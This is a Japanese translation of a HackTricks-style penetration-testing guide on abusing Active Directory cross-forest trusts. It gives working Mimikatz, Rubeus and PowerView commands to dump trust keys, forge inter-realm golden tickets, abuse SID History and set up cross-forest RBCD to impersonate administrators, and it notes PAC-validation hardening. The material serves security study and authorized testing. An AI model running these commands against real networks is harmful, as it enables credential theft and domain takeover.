# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>外部フォレストのドメイン - 一方向（受信）または双方向

{{#include ../../banners/hacktricks-training.md}}

このシナリオでは、外部ドメインがこちらを信頼している（または相互に信頼し合っている）ため、そのドメインに対して何らかのアクセス権を取得できます。

## <span class="translation-source-anchor" id="enumeration"></span>列挙

まず、**列挙**して**信頼関係**を確認する必要があります。

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*`を使うと、追加の前提条件なしでフォレスト間の悪用経路（RBCD、SIDHistory）が機能しそうかどうかをすばやく確認できます。<sup>[[2]](#references)</sup>

前回の列挙で、ユーザー **`crossuser`** が **`External Admins`** グループに所属しており、このグループは**外部ドメインの DC**に対する**管理者アクセス権**を持つことが判明しました。

## <span class="translation-source-anchor" id="initial-access"></span>初期アクセス

他方のドメインで自分のユーザーに**特別な**アクセス権が見つからなかった**場合**でも、ADの手法に戻り、**権限のないユーザーから権限昇格**を試みることができます（たとえばKerberoastingなど）。

**Powerviewの関数**を使い、次のように`-Domain`パラメーターを指定して**他のドメイン**を**列挙**できます。

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>なりすまし

### <span class="translation-source-anchor" id="logging-in"></span>ログイン

外部ドメインへのアクセス権を持つユーザーの認証情報を使って通常の方法でログインすれば、次の対象にアクセスできるはずです。

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>SID Historyの悪用

フォレスト信頼関係をまたいで[**SID History**](sid-history-injection.md)を悪用することもできます。

ユーザーが**あるフォレストから別のフォレストへ**移行され、**SID Filteringが有効になっていない**場合、**他方のフォレストのSIDを追加**できるようになり、信頼関係を**またいで**認証すると、この**SID**が**ユーザーのトークン**に**追加**されます。

> [!WARNING]
> 念のため、署名キーは次の方法で取得できます。
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

**信頼された**キーで**署名して**、現在のドメインのユーザーになりすました**TGT**を作成できます。

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>ユーザーになりすます完全な手順

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>信頼するフォレスト内のマシンアカウントを制御している場合のフォレスト間RBCD（SIDフィルタリングなし／選択的認証なし）

外部セキュリティプリンシパル（FSP）が、信頼するフォレスト内のコンピューターオブジェクトを書き換えられるグループ（例：`Account Operators`、カスタムのプロビジョニンググループ）に所属している場合、そのフォレスト内のターゲットホストで**リソースベースの制約付き委任**を設定し、そこで任意のユーザーになりすますことができます。

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

これは**SelectiveAuthenticationが無効**で、**SIDフィルタリング**によって自分が制御するSIDが除去されない場合にのみ機能します。SIDHistoryの偽造を避けられる迅速な横展開経路ですが、信頼関係のレビューでは見落とされがちです。<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>PAC検証の強化

**CVE-2024-26248**/**CVE-2024-29056**に対応するPAC署名検証の更新により、フォレスト間チケットで署名が強制されます。**互換モード**では、偽造されたフォレスト間のPAC/SIDHistory/S4U経路が、未パッチのDCで引き続き機能する可能性があります。**強制モード**では、フォレスト信頼を越える署名のない、または改ざんされたPACデータは、対象フォレストの信頼キーも保有していない限り拒否されます。レジストリによるオーバーライド（`PacSignatureValidationLevel`、`CrossDomainFilteringLevel`）が利用可能な間は、これらによって保護が弱まる可能性があります。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoft KB5037754 – CVE-2024-26248およびCVE-2024-29056に対するPAC検証の変更](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [MS-PAC仕様 – SIDフィルタリングとクレーム変換の詳細](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
